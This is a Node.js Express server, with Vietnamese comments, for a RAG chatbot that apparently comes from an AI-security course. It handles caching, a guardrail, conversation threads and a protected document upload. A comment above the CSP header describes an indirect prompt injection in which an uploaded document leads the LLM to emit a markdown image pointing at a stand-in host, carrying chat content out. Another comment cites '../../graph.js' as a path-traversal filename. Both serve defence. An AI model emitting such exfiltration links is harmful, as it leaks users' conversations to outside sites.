// =======================================================================
// API VÀ TRANG CHAT: Express server trả lời câu hỏi, quản lý hội thoại và nhận upload tài liệu.
//
// Từ cần biết:
// - thread_id: mã của 1 hội thoại, do trang chat tạo. VD "3f9a1c2e-...". Server dùng mã này để nạp lại lịch sử chat.
//   Request thiếu thread_id thì bị từ chối. Nếu tự gán 1 mã mặc định, nhiều user sẽ dùng chung 1 hội thoại.
// - signal: object báo đã hết thời gian cho 1 câu hỏi. Bước nào nhận signal thì dừng chờ khi hết giờ.
// - watcher: lệnh `node ingest.js --watch`, tự ingest file mới trong data/true_data và data/noisy_data.
//   Upload chỉ lưu file. Watcher không chạy thì chatbot chưa tìm được trong file đó.
// - preflight: request trình duyệt tự gửi trước, để hỏi server có cho trang web khác gọi không.
//   Server này không cho (không bật CORS), nên trình duyệt không gửi request thật.
//
// Luồng 1 câu hỏi (POST /query). Bước nào có câu trả lời thì dừng ở bước đó:
//   1. Exact cache (cache.js): lấy câu trả lời đã lưu của câu hỏi giống hệt.
//   2. Guardrail (guard.js): câu không hợp lệ hoặc câu chào thì trả câu soạn sẵn.
//   3. Semantic cache (cache.js): lấy câu trả lời đã lưu của câu hỏi khác chữ nhưng cùng ý.
//   4. Graph (graph.js): tìm tài liệu, rồi LLM viết câu trả lời mới.
//      Câu ngoài phạm vi mà guardrail cho lọt, hoặc câu không có tài liệu phù hợp, thì graph trả câu soạn sẵn.
// Từ câu thứ 2 của hội thoại, bước 1 và 3 được bỏ qua. Graph viết lại câu hỏi cho đủ nghĩa rồi mới tra cache.
//
// Vì sao guardrail đứng giữa 2 lớp cache:
// - Exact cache đứng trước được, vì câu hỏi phải qua guardrail rồi mới được lưu vào cache.
//   Sửa luật guardrail thì phải tăng ANSWER_VERSION trong cache.js. Quên tăng thì câu vừa bị cấm vẫn được trả lời từ cache.
// - Semantic cache phải đứng sau, vì câu mới khác chữ với câu đã lưu nên chưa được kiểm tra.
//
// Tin nhắn dừng ở guardrail, bị graph từ chối, hoặc gặp lỗi vẫn được lưu vào Postgres,
// để trang chat hiện lại được khi mở hội thoại cũ. Field guardrail đánh dấu các tin nhắn này.
// Ở các lượt sau, các tin nhắn này không được gửi cho LLM, và không tính là câu đầu tiên của hội thoại.
// VD user chào rồi mới hỏi "k8s là gì": câu hỏi này vẫn là câu đầu tiên, nên vẫn được dùng cache.
//
// Bảo vệ upload (không cần đăng nhập, mà file upload sẽ vào kho tài liệu LLM đọc):
// - Chỉ nghe ở 127.0.0.1, nên máy khác trong mạng không gọi được.
// - Chỉ nhận Content-Type application/octet-stream, để trang web lạ không tự upload được file:
//     gửi octet-stream → trình duyệt hỏi preflight và chặn
//     gửi text/plain   → không cần preflight, nhưng server từ chối (lỗi 415)
// - Chỉ nhận đuôi trong config.SUPPORTED_EXTS, tối đa 30 MB, không ghi đè file cùng tên.
//
// Trace: mỗi câu hỏi là 1 trace trên LangSmith, project "enterprise-rag".
//   Câu hỏi, chunk và câu trả lời đều được gửi lên LangSmith (cloud).
//   Không muốn gửi thì đặt LANGSMITH_TRACING=false trong .env.
//
// Cách chạy (cần Qdrant, Bifrost, NeMo, Postgres, Redis, Ollama đang chạy):
//   node 07-ai-security-bootcamp/06-enterprise-rag/server.js            → mở http://127.0.0.1:8000
//     Thêm --no-prompts để log không in system prompt.
//   node 07-ai-security-bootcamp/06-enterprise-rag/ingest.js --watch    → chạy ở terminal khác, để file upload được ingest
// =======================================================================

require("../../_shared/polyfill");

const crypto = require("crypto");
const fs = require("fs");
const path = require("path");

const express = require("express");
const { traceable } = require("langsmith/traceable");
const { z } = require("zod/v4");

const { logQuestion } = require("../helpers/log");

const {
  cacheKey,
  connectCache,
  getExactAnswer,
  getSemanticAnswer,
  saveAnswer,
} = require("./cache");
const config = require("./config");
const {
  ask,
  deleteThread,
  getThreadMessages,
  listThreads,
  ragAgent,
  saveTurn,
  setupCheckpointer,
} = require("./graph");
const { checkMessage } = require("./guard");
const { enableStepLog, logTotal, withLog } = require("./step-log");

const HOST = "127.0.0.1";
const PORT = Number(process.env.RAG_PORT) || 8000;
const UPLOAD_DIR = path.join(config.DATA_DIR, "true_data");
const MAX_UPLOAD_MB = 30;
// Thời gian tối đa cho cả câu hỏi. Mỗi service có giới hạn riêng, nhưng các bước chạy nối tiếp,
// nên vài service cùng chậm thì user phải chờ nhiều phút.
const REQUEST_TIMEOUT_MS = Number(process.env.RAG_TIMEOUT_MS) || 120_000;
const ERROR_REPLY = "Lỗi khi xử lý câu hỏi. Thử lại sau.";
// VD "3f9a1c2e-7b4d-4e1a-9c3b-2d8e6f0a1b2c".
const THREAD_ID_PATTERN = /^[A-Za-z0-9-]{8,64}$/;

const QuerySchema = z.object({
  q: z.string().trim().min(1).max(2000),
  thread_id: z.string().regex(THREAD_ID_PATTERN),
});

// Các hội thoại đang có câu hỏi chạy dở. VD Set { "3f9a1c2e-..." }.
// Vì sao cần: user mở 2 tab và gửi 2 câu cùng lúc vào 1 hội thoại. Cả 2 câu cùng đọc 1 lịch sử chat cũ,
// rồi mỗi câu ghi đè 1 bản mới. Bản ghi sau không có câu hỏi và câu trả lời của bản ghi trước, nên lịch sử mất 1 lượt.
//
// Có 4 cách xử lý câu hỏi đến sau:
//   reject:    từ chối, user tự gửi lại.
//   enqueue:   xếp hàng, chờ câu trước xong rồi chạy.
//   interrupt: dừng câu trước, giữ phần đã chạy, rồi chạy câu mới.
//   rollback:  dừng câu trước, xóa phần đã chạy, rồi chạy câu mới.
// Server này dùng reject. Trang chat đã khóa nút gửi khi đang chờ, nên lỗi này chỉ gặp khi mở 2 tab.
// Lúc đó tab thứ 2 chưa hiện câu trả lời mới nhất, nên user cần tải lại trang trước khi hỏi tiếp.
// Set nằm trong RAM của 1 process. Chạy nhiều server thì phải lưu ở nơi dùng chung, VD Redis.
const runningThreads = new Set();
const BUSY_ERROR =
  "Hội thoại này đang trả lời một câu hỏi khác. Chờ xong rồi tải lại trang.";

const app = express();

// Header CSP: trình duyệt chỉ được tải ảnh, script, CSS từ chính server này.
// Tài liệu upload có thể dụ LLM viết ![](https://web-la.com/?q=<nội dung chat>) vào câu trả lời.
// Không có header này thì trình duyệt tự tải ảnh đó, và nội dung chat bị gửi tới web-la.com.
// data: là ảnh viết thẳng trong HTML, không gửi request ra ngoài. Icon của trang dùng loại này.
// Phải đặt trước express.static, vì static trả file xong là dừng, không chạy tới middleware phía sau.
app.use((req, res, next) => {
  res.setHeader(
    "Content-Security-Policy",
    "default-src 'self'; img-src 'self' data:",
  );
  next();
});

app.use(express.static(path.join(__dirname, "public")));

// 2 thư viện trang chat dùng, lấy thẳng từ node_modules:
// - marked: đổi Markdown của câu trả lời thành HTML.
// - DOMPurify: xóa phần chạy được script khỏi HTML đó.
app.get("/vendor/marked.js", (req, res) => {
  res.sendFile(
    path.join(path.dirname(require.resolve("marked")), "marked.umd.js"),
  );
});

app.get("/vendor/purify.js", (req, res) => {
  res.sendFile(
    path.join(path.dirname(require.resolve("dompurify")), "purify.min.js"),
  );
});

app.get("/health", (req, res) => {
  res.json({ status: "ok" });
});

// Sơ đồ graph dạng Mermaid. Dán vào https://mermaid.live để xem hình.
app.get("/graph", async (req, res) => {
  const graph = await ragAgent.getGraphAsync();
  res.type("text/plain").send(graph.drawMermaid());
});

/**
 * Đọc lịch sử chat, bỏ các tin nhắn đã dừng ở guardrail, bị graph từ chối, hoặc gặp lỗi.
 * Dùng để gửi cho guardrail, và để biết câu mới có phải câu đầu tiên của hội thoại không.
 */
const loadHistory = withLog("history", async (threadId) => {
  const messages = await getThreadMessages(threadId);
  return messages.filter((message) => !message.guardrail);
});
const saveTurnWithLog = withLog("save_turn", saveTurn);

/**
 * Chờ promise, nhưng hết thời gian thì ném lỗi luôn.
 * Dùng cho 2 lần tra cache ở ngoài graph, vì các hàm tra cache không nhận signal.
 * Việc tra cache vẫn chạy tiếp, chỉ là không ai chờ kết quả nữa.
 */
function waitUntilAborted(promise, signal) {
  return new Promise((resolve, reject) => {
    promise.then(resolve, reject);
    if (signal.aborted) reject(signal.reason);
    signal.addEventListener("abort", () => reject(signal.reason), {
      once: true,
    });
  });
}

/**
 * Trả lời 1 câu hỏi: exact cache, guardrail, semantic cache, rồi tới graph.
 * Bước nào có câu trả lời thì dừng ở bước đó.
 *
 * @param {string} question Câu hỏi của user.
 * @param {string} threadId Mã của hội thoại.
 * @param {string} messageId Id của câu hỏi trong lịch sử chat.
 * @param {AbortSignal} signal Báo hết thời gian cho câu hỏi.
 * @returns {Promise<{answer: string, plan: string[], sources: object[]}>}
 * - plan: các bước đã chạy. VD ["Cache: exact hit", "Guardrail: skipped", "Graph: skipped"].
 * - sources: các chunk có citation trong câu trả lời, không phải cả 5 chunk đã gửi cho responder.
 *   citation là số [n] responder ghi sau mỗi ý, cho biết ý đó lấy từ chunk thứ n. number là số đó.
 *   VD [{ number: 2, source: "true_data/cronjobs.docx", chunkIndex: 3, text: "..." }].
 *   Câu trả lời không dùng tài liệu (VD câu chào) thì sources là [].
 */
async function runPipeline(question, threadId, messageId, signal) {
  const history = await loadHistory(threadId);

  // Câu đầu tiên của hội thoại (history rỗng) thì tra cache ngay tại đây.
  // Từ câu thứ 2, user hay hỏi dựa vào câu trước. VD "Làm sao để tắt nó?".
  // Câu đó phải được viết lại cho đủ nghĩa rồi mới tra cache được. Graph làm cả 2 việc này, nên ở đây key là null.
  const key = history.length === 0 ? cacheKey(question) : null;
  const exact = key
    ? await waitUntilAborted(getExactAnswer(key), signal)
    : null;
  if (exact) {
    await saveTurnWithLog(threadId, question, exact.answer, {
      messageId,
      sources: exact.sources,
    });
    return {
      ...exact,
      plan: ["Cache: exact hit", "Guardrail: skipped", "Graph: skipped"],
    };
  }

  const guard = await checkMessage(question, history, signal);
  if (!guard.passed) {
    await saveTurnWithLog(threadId, question, guard.reply, {
      messageId,
      guardrail: guard.intent,
    });
    return {
      answer: guard.reply,
      plan: [`Guardrail: ${guard.intent}`, "Graph: skipped"],
      sources: [],
    };
  }

  const similar = key
    ? await waitUntilAborted(getSemanticAnswer(question), signal)
    : null;
  if (similar) {
    await saveTurnWithLog(threadId, question, similar.answer, {
      messageId,
      sources: similar.sources,
    });
    return {
      answer: similar.answer,
      sources: similar.sources,
      // plan được gửi cho user, nên không ghi câu hỏi cũ vào đây. Câu đó có thể do người khác hỏi.
      plan: [
        "Guardrail: passed",
        `Cache: semantic hit (similarity ${similar.similarity.toFixed(2)})`,
        "Graph: skipped",
      ],
    };
  }

  const result = await ask(question, threadId, { messageId, signal });
  // sources rỗng thì không lưu vào cache. sources rỗng khi:
  // - Câu trò chuyện, câu bị từ chối, hoặc câu không tìm thấy tài liệu.
  // - Responder không ghi citation nào trong câu trả lời. Khi đó không biết câu trả lời có đúng với tài liệu không.
  if (key && result.sources.length > 0) {
    // Không await, để user nhận câu trả lời ngay, không phải chờ embed câu hỏi và ghi Redis.
    saveAnswer(key, question, result).catch((error) => {
      console.error(`Không lưu được cache: ${error.message}`);
    });
  }
  return {
    ...result,
    plan: [
      "Guardrail: passed",
      ...(key ? ["Cache: miss"] : []),
      ...result.plan,
    ],
  };
}

/**
 * Chạy runPipeline và ghi thành 1 trace tên rag_query trên LangSmith.
 * Trace gồm input, output, thời gian của runPipeline và của các hàm con có bọc traceable.
 * Nhờ thread_id, LangSmith gom được các câu hỏi cùng hội thoại.
 */
function answerQuestion(question, threadId, messageId, signal) {
  // Bọc thêm 1 hàm để input trên trace chỉ có question và threadId, không có signal.
  const run = (q, id) => runPipeline(q, id, messageId, signal);
  return traceable(run, {
    name: "rag_query",
    run_type: "chain",
    metadata: { thread_id: threadId },
  })(question, threadId);
}

/** Lưu lượt bị lỗi vào lịch sử chat, đánh dấu "ERROR". Không lưu được thì chỉ in log, để user vẫn nhận câu báo lỗi. */
async function saveErrorTurn(threadId, question, messageId) {
  try {
    await saveTurnWithLog(threadId, question, ERROR_REPLY, {
      messageId,
      guardrail: "ERROR",
    });
  } catch (error) {
    console.error(`Không lưu được lượt bị lỗi: ${error.message}`);
  }
}

app.post("/query", express.json({ limit: "10kb" }), async (req, res) => {
  const parsed = QuerySchema.safeParse(req.body);
  if (!parsed.success) {
    res.status(400).json({
      error: "Cần q (1–2000 ký tự) và thread_id (8–64 ký tự: chữ, số, dấu -).",
    });
    return;
  }
  const { q, thread_id } = parsed.data;
  if (runningThreads.has(thread_id)) {
    res.status(409).json({ error: BUSY_ERROR });
    return;
  }
  // Phải thêm vào Set trước lệnh await đầu tiên. Nếu thêm sau, request thứ 2 có thể chen vào giữa và không bị chặn.
  runningThreads.add(thread_id);
  const messageId = crypto.randomUUID();
  try {
    const start = Date.now();
    logQuestion(q, `thread ${thread_id}`);
    const signal = AbortSignal.timeout(REQUEST_TIMEOUT_MS);
    const result = await answerQuestion(q, thread_id, messageId, signal);
    logTotal(result.plan, Date.now() - start);
    res.json({
      question: q,
      answer: result.answer,
      thought_process: result.plan,
      sources: result.sources,
    });
  } catch (error) {
    // Chi tiết lỗi chỉ in ở server. Gửi cho trình duyệt thì lộ URL nội bộ, tên model, có khi cả prompt.
    console.error(`POST /query lỗi, thread_id=${thread_id}:`, error);
    await saveErrorTurn(thread_id, q, messageId);
    res.status(500).json({ error: ERROR_REPLY });
  } finally {
    runningThreads.delete(thread_id);
  }
});

// ===== HỘI THOẠI (sidebar) =====
// Không có đăng nhập, nên GET /threads trả mọi hội thoại trong server.
// App nhiều user thì phải lưu thread_id theo user, và chỉ trả hội thoại của user đang đăng nhập.

app.get("/threads", async (req, res) => {
  res.json(await listThreads());
});

app.get("/threads/:threadId", async (req, res) => {
  const { threadId } = req.params;
  if (!THREAD_ID_PATTERN.test(threadId)) {
    res.status(400).json({ error: "thread_id không hợp lệ." });
    return;
  }
  const messages = await getThreadMessages(threadId);
  if (messages.length === 0) {
    res.status(404).json({ error: "Không có hội thoại này." });
    return;
  }
  res.json({ id: threadId, messages });
});

app.delete("/threads/:threadId", async (req, res) => {
  const { threadId } = req.params;
  if (!THREAD_ID_PATTERN.test(threadId)) {
    res.status(400).json({ error: "thread_id không hợp lệ." });
    return;
  }
  // Xóa lúc graph đang chạy thì graph ghi lại ngay sau đó, và hội thoại vừa xóa hiện lại trong sidebar.
  if (runningThreads.has(threadId)) {
    res.status(409).json({ error: BUSY_ERROR });
    return;
  }
  await deleteThread(threadId);
  res.status(204).end();
});

// Lưu 1 file vào data/true_data. Tên file ở query string, nội dung file là body.
// VD POST /documents?filename=cronjobs.docx
app.post(
  "/documents",
  express.raw({
    type: "application/octet-stream",
    limit: `${MAX_UPLOAD_MB}mb`,
  }),
  (req, res) => {
    // Content-Type khác octet-stream thì express.raw không đọc body, nên req.body không phải Buffer.
    if (!Buffer.isBuffer(req.body) || req.body.length === 0) {
      res.status(415).json({
        error:
          "Gửi nội dung file làm body, kèm Content-Type: application/octet-stream.",
      });
      return;
    }

    const fileName = String(req.query.filename || "");
    // Từ chối tên file có thư mục. VD "../../graph.js" sẽ ghi ra ngoài data/true_data.
    if (
      !fileName ||
      fileName !== path.basename(fileName) ||
      fileName.startsWith(".")
    ) {
      res.status(400).json({ error: "Tên file không hợp lệ." });
      return;
    }
    if (!config.SUPPORTED_EXTS.includes(path.extname(fileName).toLowerCase())) {
      res.status(400).json({
        error: `Chỉ nhận file ${config.SUPPORTED_EXTS.join(", ")}.`,
      });
      return;
    }

    try {
      // wx: file đã có thì báo lỗi EEXIST. Nếu ghi đè, tài liệu cũ bị thay bằng file vừa upload.
      fs.writeFileSync(path.join(UPLOAD_DIR, fileName), req.body, {
        flag: "wx",
      });
    } catch (error) {
      if (error.code === "EEXIST") {
        res.status(409).json({ error: `Đã có file ${fileName}.` });
        return;
      }
      throw error;
    }

    console.log(`POST /documents: đã lưu true_data/${fileName}`);
    res.status(201).json({
      filename: fileName,
      message:
        "Đã lưu. Nếu ingest.js --watch đang chạy, file được ingest sau vài giây.",
    });
  },
);

// Lỗi chưa bắt ở các route trên. Không có đoạn này thì Express trả trang HTML kèm stack trace.
app.use((error, req, res, next) => {
  if (error.type === "entity.too.large") {
    res.status(413).json({ error: `File lớn hơn ${MAX_UPLOAD_MB} MB.` });
    return;
  }
  if (error.type === "entity.parse.failed") {
    res.status(400).json({ error: "Body không phải JSON hợp lệ." });
    return;
  }
  console.error(`${req.method} ${req.path} lỗi:`, error);
  res.status(500).json({ error: "Lỗi server." });
});

// Không mở được cổng (VD server cũ còn giữ cổng 8000) thì Express 5 truyền lỗi vào callback, không ném lỗi.
function startServer() {
  app.listen(PORT, HOST, (error) => {
    if (error) {
      console.error(`Không mở được ${HOST}:${PORT}: ${error.message}`);
      process.exit(1);
    }
    console.log(`Trang chat: http://${HOST}:${PORT}`);
  });
}

enableStepLog();
connectCache();
// Không có Postgres thì không đọc được lịch sử chat, nên dừng luôn.
setupCheckpointer()
  .then(startServer)
  .catch((error) => {
    console.error(`Không kết nối được Postgres: ${error.message}`);
    process.exit(1);
  });
